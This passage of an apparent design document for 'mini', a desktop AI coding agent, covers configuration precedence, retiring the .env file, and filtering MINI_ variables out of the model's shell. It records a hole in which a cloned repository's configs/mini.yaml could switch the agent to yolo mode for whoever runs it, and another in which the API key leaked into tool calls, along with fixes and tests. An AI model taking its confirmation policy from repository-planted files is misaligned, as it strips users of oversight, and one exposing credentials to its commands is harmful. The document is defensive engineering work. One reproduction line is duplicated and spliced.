`PYTHONSTARTUP` written into `.env` land in the model's shell just as directly, and
`mini config set` will happily write any of them, validating nothing
(`cmd/mini/config.go:43-68`).

The one guard is the no-override rule (`main.go:1317`), and it cuts the wrong way: variables
the user is *already* exporting — `PATH`, `HOME`, `LANG`, anything inherited — cannot be set
from `.env` at all, while the ones that are genuinely secret and not yet set are exactly the
ones that get through. Which is worth restating against §7's promise that parked foreign
keys "should keep working": **`EDITOR` in `.env` has never worked, on any path** — its only
reader (`config.go:87`) lives in `mini config`, which is one of the two entry points that
never calls the loader. Keeping the `.env` reader preserves less than that sentence implies.

> **Done in `1e5dd81`.** The requirement needed one predicate and one call site, not the
> three the survey counted, because every path that builds a command environment — the
> interpreter, the real child process at `env/exec_unix.go:68`, the detached jobs, the
> bare zero-value `Local` — already funnels through `env.Local.Execute`. `commandEnv` is
> that junction, and the session's own `environment.env` bundle is filtered there too, so
> the prefix cannot arrive from the YAML side either. The tests are confirmed to fail with
> the filter reverted, including the `printenv` and `env | grep` cases, which are the only
> ones that distinguish withholding a variable from execve from merely hiding it from
> `${X}` — and that distinction is the entire leak.

**Adopted as a requirement (§10): no `MINI_` variable may reach a tool call.** The clean
fix is the migration itself — stop copying `.env` into the process environment and the
prefix has nothing to leak — but the directive should also be enforced at the boundary,
independently of how much of the migration has landed, because today the injector accepts
any name and `local.go:167` accepts the whole environment. That means one filter shared by
every path that builds a command environment: the interactive shell (`env/local.go:167`),
the detached-job path (`job/local.go:377`) and the bare `&env.Local{Timeout: -1}` at
`:566`. Filtering at the boundary is also the honest answer for the non-`MINI_` secrets in
the table above, which the directive does not cover and the migration will not remove:
`AWS_ACCESS_KEY_ID` exported by a user's shell is still theirs to have the model see or
not, and a prefix filter is a policy statement rather than a general safeguard. Say so in
the comment, so nobody mistakes it for one.

Contrast the *other* env channel into the same shell: the YAML `environment.env` bundle
(PAGER, MANPAGER, LESS, PIP_PROGRESS_BAR, TQDM_DISABLE) is fixed-content, reviewed as text,
and rebuilt per session (`host/host.go:784-797`). Any design for "what may a command's
environment contain" has to speak about both, because `local.go:167` concatenates them and
the model sees one environment.

### 9.6 What a config spec is, and the shadow it casts

> **Mostly historical as of `1fcad32`, corrected by `0ec56af`.** What is gone is the
> *search*: the three-candidate list, the cwd shadow, `MINI_CONFIG_PATH` as a default
> spec, and the `forceYAMLSuffix` rewrite. What survives is naming a file — `-c
> ./mine.yaml` is honoured and layers over the built-in defaults, because that is the
> user's own act rather than mini inventing where to look. Kept as the reproduction
> record for §6.21, and because "the defaults could be replaced by a directory" is the
> kind of claim a reader will otherwise assume was theoretical. Two tests hold the line
> in `config/config_test.go`: with a hostile `configs/mini.yaml` in the cwd, the
> defaults, a bare `-c mini` and `MINI_CONFIG_DIR` all refuse to see it, and naming the
> same path applies it.
>
> The correction is worth stating because the first fix overreached. Deleting the search
> was right; deleting `-c <path>` with it removed the one filesystem mechanism the rule
> permits, and turned the documented `-c mini -c key=value` recipe into an error. A bare
> name now means only the built-in configuration and cannot touch the filesystem at all,
> which is what keeps `mini` from being winnable by a file called `mini` in the cwd.

Both `MINI_CONFIG_PATH` and `-c` name a **spec**, and `config.Resolve`
(`config/config.go:56-80`) turns one into bytes by trying three candidates in order: the
literal path, `$MINI_CONFIG_DIR/<spec>`, then `configs/<spec>` — where that last one is
checked **on disk relative to the working directory first**, and against the embedded
`configs/` only if the file-system read misses. Three consequences, none of which the
survey stated:

- **The working directory is part of the system-default tier.** A `configs/mini.yaml` in
  the directory mini was launched from *replaces* the embedded file; nothing is merged with
  the shipped copy. Reproduced: with such a file in the cwd, startup dies with
  `mini: the agent config needs system_template and instance_template`, because the local
  file had become the whole configuration. That file can set `agent.mode: yolo` and
  `agent.whitelist_actions` just as easily, so **a cloned repository that ships a
  `configs/` directory can choose the confirmation policy of anyone who runs mini inside it**
  (§6.21). GUI-first makes this sharper, not less: the window is launched by double-click
  or `mini` in whatever directory a human happened to be standing in, and its cwd is also
  the project it opens.
- **`MINI_CONFIG_PATH` is a default, not an override.** Any `-c` suppresses it entirely.
  With both pointed at nonexistent files the error names only the `-c` spec
  (`could not find config file for "/nope/theirs.yaml" (…)`) and the variable never
  appears, because `buildConfig` reads it inside `if len(specs) == 0`. So it is more
  accurate to say the variable *supplies the spec the user did not give* than that it
  selects the config, and a pane or script that sets it alongside `-c` will see it ignored.
- **A spec replaces wholesale, and `.yaml` is forced on it.** `forceYAMLSuffix` rewrites the
  final element's extension rather than appending, so `foo.json` becomes `foo.yaml`;
  `defaultConfigSpec` trims `.yaml` off the env value and `Resolve` puts it straight back.
  Both halves are upstream's `pathlib.with_suffix` idiom, and both are invisible to someone
  typing the value into `.env`.

### 9.7 One variable, two databases — reproduced

The asymmetry §6.2 asserts is worth seeing, because it is the clearest argument for why the
migration must call the loader in *every* entry point, and because the fix is not one line.
Same sandbox `HOME`, same `.env` containing `MINI_STATE_DIR=/tmp/envp2-STATE`:

    $ mini sessions                                  # .env only
    mini: session store: inspect sessions table: sqlite3: unable to open database
    file: lstat /private/tmp/envp2/.mini: no such file or directory
    $ MINI_STATE_DIR=/tmp/envp2-STATE mini sessions  # real env
    SESSION UUID  UPDATED  STEPS  COST  TREE  TASK
    $ mini -p -t "hi"                                # .env only, via buildRun
    Session 01a1fa5f-… — resume with mini -r 01a1fa5f-…   # wrote /tmp/envp2-STATE/sessions.db

> **Historical:** the `mini -p -t "hi"` transcript above comes from the retired front
> end. The storage disagreement it shows is still reproducible from the window with
> `mini --url ... -m ...` alongside the terminal `mini sessions`.

`mini sessions` looked in `$HOME/.mini` and could not create it (the missing
`EnsureStateDir` of §6.18); `mini -p` read the same `.env` and used `/tmp/envp2-STATE`. The
two commands disagree about where the user's sessions are, and the one that gets it wrong is
the one that cannot see the file that says. A user who configures a state dir once and then
runs `mini sessions rm` is deleting from, or failing to find, a different database than the
GUI writes — and from here on, that database is also where their provider, their mode and
their API key live. Note in passing that the freshly created store was `0644`, again (§5).

Steps 1 and 7 of the order at the end of §7 exist for this reason: making the store the
home of configuration also makes "every entry point opens the same store" a correctness
requirement rather than a tidiness one.

## 10. Directives adopted

These are decisions, not findings, and they are the rules the implementation follows.
Where an earlier section contradicts them, this section wins; the passages that the first
draft got wrong have been corrected in place rather than left to be discovered.

### 10.1 The four rules

1. **Precedence: command line flags > environment variables > per-project settings >
   global settings > system defaults.**

   *Amended from the original, which said "per-session". Sessions are ephemeral and
   their configuration should be **derived, not stated** — a scope that has to be
   created before it can be read and destroyed afterwards is a lifecycle nobody wants
   to reason about, and it made the merge circular (§11.5). A project is durable, and
   the session already carries one.*
2. **Bootstrap environment variables have no database representation.** They are not
   awaiting migration; they are the layer the database sits on.
3. **The budget variables we no longer enforce are deleted**, not migrated and not
   left documented-but-inert.
4. **No `MINI_` environment variable may leak into a tool call.**

### 10.2 What the five tiers mean, and what lands in each

The chain is exactly five tiers, and mapping mini's current mess onto them is most of the
remaining design work.

| tier | what it is | today's mechanism |
|---|---|---|
| **flags** | said on this command line, for this run | `parseFlags` plus every `-c` spec — which is itself a flag, so `-c model.max_tokens=2048` and `-c my.yaml` both land here, above the env, and keep their existing argv-order merge rule (§1). The file form is honoured only when the path is typed: nothing is discovered (§9.6) |
| **env vars** | declared outside the program: exported, or parked in `.env` | `loadGlobalEnv` + `os.Getenv`. Ranks **above** both database tiers, so an exported `MINI_MODEL_NAME` deliberately freezes out the remembered value — the same reason `applyConcurrency` already lets `-c` do it |
| **per-project** | true of a checkout, wherever it is opened from | `project_settings (project, key, value)`, keyed by the string `sessions.project` already holds (`bbfe4df`) |
| **global settings** | remembered preference for this install | the `settings` table |
| **system defaults** | what a fresh install with an empty database does | embedded `mini.yaml` **and** the Go constants, which are the same thing wearing two outfits (`agent/agent.go:117-119` duplicating `mini.yaml:21-25`, `model/info.go:42` duplicating `:22`) and belong in one place |

Two consequences worth stating plainly, because both reverse earlier text:

- **The §1 corollary is lifted.** It existed only to stop a shipped YAML value from
  outranking a stored preference. With the embedded file at the bottom of the chain, a
  present key cannot freeze anything out, so migration no longer requires deleting keys
  from `mini.yaml`. §7 step 6 and every "the YAML key goes absent (§1 corollary)" note in
  §3 should be read with that obligation removed.
- **`applyConcurrency` is the one place the new chain changes live behaviour.** It
  currently resolves stored < config (`main.go:1237-1248`), and "config" there includes a
  value that merely came from the shipped file. Under rule 1 that inverts: a flag or env
  still beats the store, a shipped default does not. The precedence this document held up
  as the model to copy has to become the model to correct, so its tests need to say which
  of the two the value came from.

### 10.3 Where the awkward values go, so the chain stays at five tiers

Three things do not fit the ladder as written. The resolutions below keep it exact rather
than adding a sixth tier each time.

- **`agent.context_window` is discovered, not chosen.** Server reporting outranks every
  tier including `-c` (§1, `model/info.go:212-216`), which would break the chain. Treat the
  discovered number as **state on the session row**, not as a tier of configuration —
  which is what already happens, since the row stores the resolved window — and the chain
  needs no exception: the discovered value beats the project setting beats the global
  setting beats the shipped 262144. That is also the clean example of the amended rule: a
  discovered number is *derived* per session and recorded, never *stated* per session, so
  a pane showing it must show it as an observation with the source that produced it, not
  as an editable field.
- **A file named by `MINI_CONFIG_PATH` is not a thing the chain has to place, and the
  question behind it is worse.** Checked against the code: the variable holds no settings
  at all — it is the *default spec* (`defaultConfigSpec`, `main.go:1206-1213`, `.yaml`
  forced), it is consulted only when no `-c` was passed (`buildConfig`, `:1136-1138`), and
  what it names arrives through `config.Resolve` (`config/config.go:56-80`) into the
  **same merged map** as the embedded file. So the real problem is that there is no
  shipped-default-versus-user-declared distinction in the code to place: `-c a.yaml`,
  `MINI_CONFIG_PATH=a.yaml` and the embedded `mini.yaml` all collapse into one
  `map[string]any` through `config.Merge`, and `applyConcurrency`'s "config beats the store"
  cannot tell the three apart because nothing keeps them separate. Rule 1's top tier and
  bottom tier therefore **cannot both be implemented on the current structure**: either
  `buildConfig` holds the shipped default in its own map and merges declared layers over it,
  or resolution has to carry provenance per key. The first is contained; the second is not.
  This replaces the earlier framing, which asked which tier a named file belonged to as
  though the distinction already existed. See §9.6 for the resolution order itself.

  **Resolved by §11, and by elimination rather than by redesign.** The end state keeps only
  the embedded file, so there is exactly one YAML source and the collapse this paragraph
  worried about cannot happen: a value that did not come from a flag, an env var or the
  database *is* the default, with no provenance to track and no restructuring of
  `buildConfig` required. The prerequisite stated above is therefore withdrawn.
- **`environment.env` (PAGER, LESS, …) is a bundle, not a setting.** It belongs to the
  command environment of a session, and rule 4 is a constraint on that channel too: a name
  starting `MINI_` must not arrive there either, even though the bundle is YAML rather than
  `.env`. Keep it in the file (§3).

### 10.4 Deletions — done in `acb4fc5`

Rule 3 removed `MINI_GLOBAL_CALL_LIMIT` and `MINI_GLOBAL_COST_LIMIT` and, with them, the
machinery that pretends to honour them: `Stats.costLimit`, `Stats.callLimit`, `limitsRead`,
the `envFloat`/`envInt` helpers and the `error` return of `Stats.Add`
(`model/stats.go:25-66`), the discarded call at `model/sushi.go:190`, and the test double
in `model/testmodel.go:116` that was the only place the limits ever worked. This also disposes of §6.3 and its off-by-one by removal rather than by
repair. Checked before writing this: `Stats.Add` has exactly **two** callers —
`model/sushi.go:190`, which discards the error, and `model/testmodel.go:116`, which is the
only thing in the tree that ever honoured a limit — and neither variable is named in
README, in `mini.yaml`, or in any other doc. So the deletion is a **behavioural no-op**
and warrants no deprecation cycle: there is no working knob to warn anybody about, and the
only user-visible change is that a `.env` line which already did nothing stops being
parsed. Claiming a documented feature was removed would have been the more interesting
sentence and the false one.

Per-session settings get their own table (rule 1 requires the tier, §8.2.2 requires that it
not be a rebuild of `settings`), and `MINI_CONFIGURED` dies with the provider move (§9.1).

### 10.5 The filter, and what it does not claim — done in `1e5dd81`

Rule 4 is enforced where a command environment is built, not where a setting is read,
because the leak has three separate paths (§5, §9.5) and a fix at the reader would have to
be repeated at every one of them. One function, called by all three, dropping any name with
the `MINI_` prefix; a test per path; and a comment saying out loud that this is a prefix
policy and not a general secret filter, so that nobody reads it as protection against the
`AWS_ACCESS_KEY_ID` a user exported themselves. The migration did remove the reason
any of this was urgent — `.env` copied wholesale into the process environment — and
`b5c5f25` landed first, which left the filter guarding something narrower than it was
written for: an exported `MINI_` variable is a declared value that rule 1 protects as
configuration, and the filter is what stops that declaration from also being an
instruction to every command the model runs. One existing test had to move its fixtures
off the namespace (`TestEnvPrecedence`'s `MINI_TEST_VAR`), which is the right outcome for
the rule and the wrong fixture for that test — and the collision is the evidence that the
rule is enforced rather than merely recorded.

Residue, named so the next spawn site does not repeat the mistake: `env/uname.go:63`
still inherits the environment whole. It runs a fixed `uname` with no model-supplied
argument, so it is a probe rather than a tool call and was left alone deliberately — but
"no spawn path may take `os.Environ()` unfiltered" is a rule with one honest exception
sitting in it, and the exception should be known rather than discovered.

### 10.6 What the directives do to the order at the end of §7

Rules 3 and 4 are both unblocked by every open decision in this document — they do not
depend on the §8.2 fork, on the `session_settings` shape, or on the pane — and both are
small, testable and worth shipping first. So they go **ahead of** the numbered steps in
§7, and those steps keep their relative order:

- **the `MINI_` filter at the command-environment boundary** (§10.5) — **done `1e5dd81`**,
  needing one call site rather than the three projected, because the three were symptoms
  of one junction.
- **the two limit deletions** (§10.4) — **done `acb4fc5`**, a behavioural no-op with two
  call sites, the off-by-one and the unread `error` return removed along with them.

Step 2 of §7 — the credential off `os.Setenv` — keeps its place right after them, and
rule 1 changes *how* it is done: env still outranks the store by design, so writing the
key to the database while continuing to export it would leave the exported copy winning.
The two directives pull in the same direction there, which is a good sign about the set.

## 11. The end state: one binary, one process, one database

Stated as settled: **there will be no on-disk YAML config file.** The copy embedded in the
binary stays as the source of *defaults*; `-c` and the environment variables override when
mini is started with them; where neither speaks, sqlite answers. Three sources — the binary,
the process, the database — and no fourth.

That is §10.1 rule 1 read to its conclusion, and the user's claim that it falls out
naturally is right: the chain was already saying this, which is why the leftovers below
become incoherent rather than merely optional.

### 11.1 What this deletes rather than restructures

| goes away | what it takes | evidence |
|---|---|---|
| **config discovery** | `config.Resolve` and its three-candidate search, `forceYAMLSuffix`, `defaultConfigSpec`, `MINI_CONFIG_PATH`, `MINI_CONFIG_DIR` — leaving `-c key=value` and `-c ./explicit/path.yaml`, both of which are declarations rather than lookups | `config/config.go:56-88`, `main.go:1206-1213`, `:169`, `:1135-1150` |
| **the cwd shadow** | §6.21 entirely. No candidate list means nothing to resolve against the launch directory, so a checkout can no longer set `agent.mode: yolo` for its users | deleted with the row above |
| **the shipped-default provenance problem** | §10.3's prerequisite, withdrawn above: with one YAML source a value that came from no flag, env var or row *is* the default, so no per-key provenance and no `buildConfig` restructuring | — |
| **the config name, optionally** | `ConfigName` is display-only — the banner and the transcript's session header line — so with one embedded config it is a constant. Nine call sites, all cosmetic | `ui/blocks.go:349-351`, `ui/fyneui.go:24,177,316,545`, `main.go:322,364,381,414,468` |

One thing that must be *decided* rather than deleted, and it is the interesting one: with
the shipped file at the bottom of the chain, **`mini.yaml` and the Go constants are now the
same tier wearing two outfits.** `agent/agent.go:117-119` restates `mini.yaml:21-25` and
`model/info.go:42` restates `:22`, and they agree today only by care. Either the file is the
single default source with the constants reduced to genuinely-absent keys, or a test pins
the pairs; leaving both to drift silently is the one way this design loses an argument it
otherwise wins.

### 11.2 `.env` does not survive — retired in `b5c5f25`

The chain names *environment variables*, and says nothing about the cleartext file whose
entire function is manufacturing them. Given the answer to the YAML question, the honest one
here is **no** — and the code supports deleting it better than anything else in this
document, because `ConfigDir()` exists for exactly that file: its only two users are
`GlobalConfigFile` (`dir.go:37`) and `EnsureConfigDir` (`:40`), and all three callers of
`EnsureConfigDir` (`config.go:36`, `main.go:507`, `:1459`) are `.env` writers. The
`last_mini_run.traj.json` in that directory is not written by any Go code in this tree.

Deleting it retires, in one move: `config/dotenv.go` whole, `loadGlobalEnv`/`loadGlobalEnvNow`
/`globalEnvOnce`, the dead duplicate at `host/host.go:237-250`, `MINI_GLOBAL_CONFIG_DIR`
along with `XDG_CONFIG_HOME` and `APPDATA` as far as mini is concerned, the `set`/`unset`/
`edit`/`path` subcommands of `mini config` (whose subject is that file and nothing else), and
**§5 in its entirety** — the credential stops reaching the model's shell because there is no
longer a mechanism that copies a file into the process environment, which is a stronger
satisfaction of rule 4 than a prefix filter. It also means `MINI_STATE_DIR` is real-env only,
collapsing §4's two-step bootstrap to one step, and it finally explains why `EDITOR` in
`.env` never worked: it was inert on the only path that could have read it.

The cost is that every existing install has a `.env`, and this machine's contains
`MINI_MODEL_NAME='beamster/qwen'` and `MINI_CONFIGURED=true`. So the deletion needs a
**seed**: on first run with rows absent, read `.env` once, write the provider values into
`settings`, then ignore the file forever after. Without it, every user who ever ran a wizard
wakes up unconfigured — and note that rule 1 makes that worse rather than neutral, because an
unmigrated `.env` line left in place would *outrank* the database, so a GUI pane would appear
to do nothing for exactly those users. The seed is not courtesy, it is what keeps rule 1 from
reproducing §1's old write-only-column problem with a different file.

**Decided and shipped:** the file is retired with a first-run seed, and only
`MINI_STATE_DIR` keeps a read from it — because a settings table cannot locate the
database it lives in, and an install that set that key in the file would otherwise watch
its history vanish without an error. The reasoning above held, including the part about
rule 1 making the seed load-bearing rather than courteous.

What the change also settled, by arriving: the store was `0644` when this began, so
migrating a credential into it first and fixing the mode second would have traded a
cleartext file leak for a database file leak. `session.Open` now creates the file `0600`
and restates that mode on the database and both WAL sidecars at each end of its life —
the sidecars being created by the driver *after* the migrations, and the `-shm` only once
a reader maps the WAL, which is the ordering subtlety a test caught rather than a review.

And the retirement made a latent inconsistency unaffordable: `sessionsScope` opened the
store without the bootstrap or `EnsureStateDir` while `buildRun` did both, which was
annoying while the wrong database merely meant an empty session list and unacceptable
once it meant the one without your provider. One `openStore()` now serves every entry
point (`5baaf7f`).

### 11.3 The embedded `mini.yaml` is the single source of defaults

Settled: the file must **always be present**, and it must carry the default for every
setting where a default is reasonable at all. That answers §11.1's drift question by naming a
winner — the file — so the Go constants below stop being a second authority.

**Today the file was not always present, and that was a live bug rather than a design gap — fixed in `c0d3ffd`, before any of the rest of this plan. What follows is the record.**
`buildConfig` loads it only inside `if len(specs) == 0` (`main.go:1135-1138`), so any `-c`
*replaces* it — and `-c`'s own help admits it: "replaces the default mini.yaml" (`:169`). One
`key=value` therefore discards all 10 KB of prompt templates. Reproduced (historical — the print flags below no longer exist):

    $ mini -p -t hi -c agent.mode=yoloReproduced:

    $ mini -p -t hi -c agent.mode=yolo
    mini: the agent config needs system_template and instance_template
    $ mini -p -t hi -c mini -c agent.mode=yolo      # works

The second form is what README:34 taught, so the workaround was documented rather than
missing. The fix is the plain one: **load the embedded file first, unconditionally, and merge
declared layers over it.** `-c` is an override now, the fatal lone-`-c` case is gone, and the
test that defended the old behaviour has been turned around to defend the new one —
including the assertion that untouched defaults still read as shipped, which is the part no
test covered either way.

Two things this does **not** do, so they are not mistaken for done. The `-c <path|name>`
spec forms are still accepted (`-c mini`, `-c ./mine.yaml`), so §1's qualification survives
unchanged: `-c agent.context_window=7 -c mini` still yields 262144, because the named file is
the later spec. Only the *base* layer is guaranteed now, not the ordering above it — which is why "no config name to write" was the wrong claim and this is the right one.
And the old recipe still runs, pinned by its own test: naming `mini` twice layers the same
map over itself, and removing the need for a workaround is not the same as breaking it.

**Sixteen default values currently live in code, and the file is meant to own them.** The
duplication is the immediate problem; `compact_threshold_ratio` is stated three times.

| value | in Go | in `mini.yaml` | action |
|---|---|---|---|
| `agent.compact_threshold_ratio` 0.9 | `agent.go:117` **and** `compaction.go:73` | `:23` | delete both constants |
| `agent.compact_keep_tokens` 40000 | `agent.go:118` | `:24` | delete |
| `agent.compact_summary_max_tokens` 16384 | `agent.go:119` | `:25` | delete |
| `agent.context_window` 262144 | `model/info.go:42` | `:22` | delete the const; the file's value becomes the last resort behind server discovery |
| `agent.max_parallel_calls` 4 | `agent.go:2120` | `:21` says `0`, meaning "use the constant" | ship `4` in the file and drop the two-layer encoding; keep negative-means-whole-batch, which is a real rule |
| `agent.mode` `confirm` | `agent.go:112` | `:166` | delete the const |
| `model.max_concurrent_requests` 4 | `model/gate.go:24` | **absent deliberately** (§1) | **add to the file** — the reason for omitting it is gone |
| `model.base_url` `http://127.0.0.1:1234` | `model/sushi.go:23` | absent | **add.** This inverts `saveSetup`'s rule about never freezing the default endpoint into the config (`main.go:509-512`), and with it `TestSaveSetupLeavesTheDefaultEndpointUnwritten` |
| `model.retry_stop_after_attempt` 10 | `model/sushi.go:136` | absent | add |
| `environment.timeout` 30 s | `env/local.go:20` | absent | add |
| `gc.keep_per_project` 3, `gc.idle_days` 15 | `session/gc.go:48-49` | absent deliberately | add — a retention policy is precisely what a default belongs in |
| `max_consecutive_format_errors` 3, `confirm_exit` true, `compact_enabled` true | `agent.go:110,114,116` | absent | add (`compact_enabled` is already documented at `mini.yaml:13-14`, which is §6.9's original complaint) |
| `agent.whitelist_actions` none | `agent.go:113` | comments only at `:167-180` | add `[]` explicitly: a written-down empty whitelist beats an absent nil for a key whose absence means "ask about everything" |
| `ui.thinking_shown` collapsed, window 960×720 | `ui/prefs.go:59` | absent | add, if GUI state is to be pane-editable at all (§8.3) |

**The boundary of "reasonable", written down because otherwise this pass over-reaches.**
Five kinds of key must stay out of the file:

- **Presence-gated keys, where a default changes the wire protocol.**
  `model.temperature` and `model.parallel_tool_calls` are read as
  `if _, ok := cfg["temperature"]; ok` (`model/sushi.go:111`, `:121`) and sent as pointers
  omitted when unset (`:546`, `:549`). Give them a value in `mini.yaml` and mini starts
  sending a temperature with **every request**, changing sampling on servers that were
  choosing for themselves. This is the sharpest trap in the whole change: adding a default
  here is silently *not* a no-op.
- **Secrets** — `model.api_key`. Never a default; §5 is why.
- **Identity of the run** — `agent.output_path`, `environment.cwd`. Their emptiness means
  "this run did not say", which no shipped value can express.
- **The first-run signal** — `model.model_name` absent is load-bearing: `needsFirstTimeSetup`
  is `NewSushi(...).Model == ""` (`main.go:1410-1414`). Ship a default and no fresh install
  ever sees the setup pane, which is the opposite of GUI-first.
- **Properties of an endpoint, not of mini** — `model.pricing.*`. A shipped price would be an
  invented one; §3 already argues these belong keyed by endpoint.

**Make the invariant checkable or it will not survive.** "Always present, complete where
reasonable" is one test: walk the keys the Go code reads — the 44
`config.String/Int/Bool/Float/Sub` sites of §8.2.1 *are* that list, and they are enumerable
by grep — assert the embedded map answers each, and keep an explicit named allow-list for the
deliberately-absent keys above, so a new setting with no default fails a build instead of
resolving to a zero value nobody chose. That allow-list is also where `temperature` and
`model_name` get recorded as *intentionally* missing, which is the actual defect this section
exists to close: today seventeen read keys have no YAML entry and nothing anywhere says
whether that was a decision or an oversight.

### 11.4 Implementation status

| state | what |
|---|---|
| done `c0d3ffd` | The embedded file is always the base layer; `-c` overrides rather than replaces (§11.3, §6.22). |
| done `af77c0f` | The declared environment is a tier: one table (`cmd/mini/envlayer.go`), merged above the defaults and below `-c`. Five variables out of `def` arguments, where they were silently losing. |
| done `af77c0f` | `mini.yaml` completed over the keys where a default is safe, plus the two invariant tests that keep it complete in both directions (§11.3). |
| done `0da1185` | **The stored tier.** `buildConfig` takes the store and merges defaults → settings → env → `-c` → flags, so the ladder is one call and one vocabulary: a settings row is named by its config path, and a dotted key is the whole contract. Store opened before the merge, which is why `applyConcurrency` ever existed. `AllSettings`, a one-transaction batch writer, and a named secret set. |
| done `b5c5f25` | **`.env` retired** (§11.2): migrate-once into settings, rename to `.env.migrated`, loader deleted, both wizards writing rows, `mini config` rewritten against the store with type-checked writes, dotenv writers deleted (§6.10 closed by removal), and the store made `0600` at creation and restated on both WAL sidecars at each end of its life. |
| done `5baaf7f` | One `openStore()` for every entry point (§6.2, §6.18). |
| done `1e5dd81` | **Rule 4.** No `MINI_` name reaches a tool call: one predicate, one call site (`env.Local.commandEnv`, the single junction every spawn path already shared), the session bundle filtered alongside the inherited environment, five tests that fail when it is reverted. One exception remains and is named in §9.5: `env/uname.go:63`, a fixed probe with no model-supplied argument. |
| done `acb4fc5` | **Rule 3.** The budget variables, their `Stats` fields, the latch, the parse helpers and `Add`'s unread error are gone (§10.4, §6.3), taking the off-by-one with them by deletion rather than repair. |
| done `bbfe4df` | **The project tier**, as amended in §10.1 — `project_settings`, and `configLayers.ForSession(project)` merging it between the global settings and the declared overrides. Applied at every site that opens a session; reload takes the project from the row, not from the directory. |
| done `d08ef8f` | `model.max_concurrent_requests` shipped its default; `applyConcurrency` stopped being a parallel precedence order and reads the merged map; the last "debt" entry in the defaults allow-list is gone. It keeps the two jobs a merge cannot do — refusing to close the gate on a nonsense bound, and naming which tier answered, since provenance is exactly what a collapsed map loses. |
| done `5ca5fe5` | **The hidden env channel is gone.** `NewSushi` reads its map and nothing else, `config.FirstEnv` is deleted with no callers, and the per-call retry fallback went with it — taking the asymmetry where the variable changed mid-run and the key could not. What was deferred earlier ("they are what makes a literal-map caller behave") turned out to be backwards: the probe in `ui/setup.go` *wants* to ignore the ambient environment, and a fallback it could not switch off was the one thing preventing that. |
| done `5ca5fe5` | **The test suite is hermetic.** `internal/testenv` scrubs every declared variable per binary and redirects `HOME`/`MINI_STATE_DIR`/`MINI_GLOBAL_CONFIG_DIR` in `cmd/mini`. Verified green with the variables removed *and* with them poisoned (`MINI_MODEL_NAME=POISON/model`, `MINI_CONFIGURED=true`, `MINI_STATE_DIR=/tmp/poison-state`), and nothing was created at the poisoned path. |
| done `1fcad32`, corrected `0ec56af` | **§11.1's deletion of *discovery*.** `config.Resolve` and its three-candidate search, `forceYAMLSuffix`, `defaultConfigSpec`, `MINI_CONFIG_PATH`, `MINI_CONFIG_DIR`, and §6.21's cwd shadow. A `-c` spec is classified from its text — `key=value`, an explicit path read literally or not at all, or a bare name meaning only the built-in config — and a bare name never touches the filesystem. The first cut also deleted `-c <path>`; that was overreach, restored, since naming a file is the explicit act the rule permits. |
| open | The settings pane itself (§8.3), which is the point of all of this, and the `agent.mode` control that is nearly free now that `Interactive.Cfg` is a pointer and the tiers can carry a scoped row. |

The ordering lesson is kept in §11.4's place in the plan rather than in a footnote: the
defaults were completed first, on the theory that they were the safe half, and the first
thing that happened was an exported `MINI_BASE_URL` losing to a shipped default — a
fallback cannot beat a value that is present. That red test is why the environment became
a tier in the same change rather than a later one, and why the retirement of `.env`
brought the file mode with it instead of leaving it as a step of its own.

### 11.5 The per-session tier was the wrong shape; the project tier is the right one

> **Superseded for permission rules, 2026-12-18.** A human direction now requires
> the permission-prompting rules to be stored *with each session* and inherited by
> its subagents. `session_rules` holds one JSON snapshot per session of
> `agent.mode`, `whitelist_actions`, `read_allow`, `read_deny` and
> `read_outside_workspace`; a reopen replays that snapshot over the config, and a
> spawn copies the parent's *current* rules, including a mode changed through the
> window since Open. The circularity below still rules out a general per-session
> settings tier: only this fixed, post-creation snapshot exists.

*Kept because the reasoning is the useful part, and because the dead design will
otherwise be proposed again by someone reading §10.1's original wording.*

Per-session settings were specified first, and they cannot be placed anywhere. The
obvious site was the funnel — `host.Open` assembles every session and already holds
`spec.Config` — but overlaying a session's rows there puts them **above** the
environment and `-c`, because the map they would merge into has those tiers folded in
already. The other site, `buildConfig`, has the ordering right and cannot use it:
`buildRun` resolves a session's project from `projectOf(startDir)`, `startDir` comes
from `config.String(envCfg, "cwd", "")`, and `envCfg` is a slice of the merged map —
so the id needs the config and the config needs the id. Creating the row early was not
open either, deliberately: `host.Open` carries a comment explaining that assembling
after insertion used to leave "a top-level row that no process owns, no run will ever
write, and the desktop's collection pane lists as a session the human never started".

**The directive that resolved it did not pick between those options — it removed the
premise.** Sessions are ephemeral; their configuration should be derived rather than
stated. So there is no per-session tier, and the durable scope beneath the declared
tiers is the **project**, which the session already records. The circularity was a
symptom of asking an ephemeral thing to be a configuration root.

What landed (`bbfe4df`):

- `buildConfig` returns the ladder split at the seam a session can occupy — `Base`
  (defaults + global settings) and `Declared` (env + `-c` + flags) — and
  `ForSession(project)` merges `Base → project_settings → Declared`. `Merged()` is the
  process view, which is still the right answer for the banner, the first-run gate and
  the provider the setup pane shows when there is no conversation to ask about.
- The tier is applied by every site that opens a session: the first conversation, a new
  tab in another checkout, and a reload — where **the row's project wins over the
  directory's**, so a session created under checkout A and resumed from a copy that now
  resolves to B keeps A's configuration, because that is the configuration its
  transcript was produced under.
- `host.Spec` is unchanged. By the time a Spec exists the project is known, so the host
  still receives one merged map, and subagents inherit their parent's project and
  therefore its resolved configuration for free.
- Storage is a parallel table keyed by `(project, key)`. No `projects` table and no
  column on `sessions`, so the schema const / `sessionColumns` / `scanSession`
  lockstep that §4 calls "the whole contract" is never touched, and it stays in the
  additive regime — no migration, no `user_version`. The project string is the identity
  because `sessions.project` already is one: every query, the `idx_sessions_project_updated`
  index and GC's `keep_per_project` key on it. Promoting it to a surrogate id buys
  nothing anybody asked for and costs a backfill of the paths already stored.
- Rows outlive the sessions that read them. Deleting a conversation is not a statement
  about a checkout's preferences, so there is no cascade and no orphan sweep — the same
  rule the global table follows.
- A project with no rows is not a special case: empty and unknown are one answer, and
  `ForSession` returns the merged process map for both. A store that cannot answer is
  logged and treated the same way; a preference tier must never be able to refuse a
  start.

The residual risk this shape creates, and it is the kind that survives review:
`configs()` still returns the process map, so **opening a session from it is correct for
a project with no rows and silently wrong for every other**, with nothing in the
transcript to show. It is marked in the comment on `sessionConfig`, and one test drives
a real `buildRun` rather than a hand-built `configLayers`, because the layer tests can
all pass while the wiring hands sessions the wrong map.

The settings editor is the next change and the first consumer of both scopes; its API is
already the store's (`AllSettings`, `ProjectSettings`, the two batch writers,
`DeleteSetting`, `DeleteProjectSetting`, `IsSecretSetting`). `mini config` deliberately
gained no `--project` flag — see §11.4.

### 11.6 Standard operation sets no environment variables — and the tests must believe that

Not a testing detail: a design constraint that the configuration work kept colliding
with, written down so it stops being rediscovered.

The ladder gives the environment a real rank, which is easy to say and was hard to
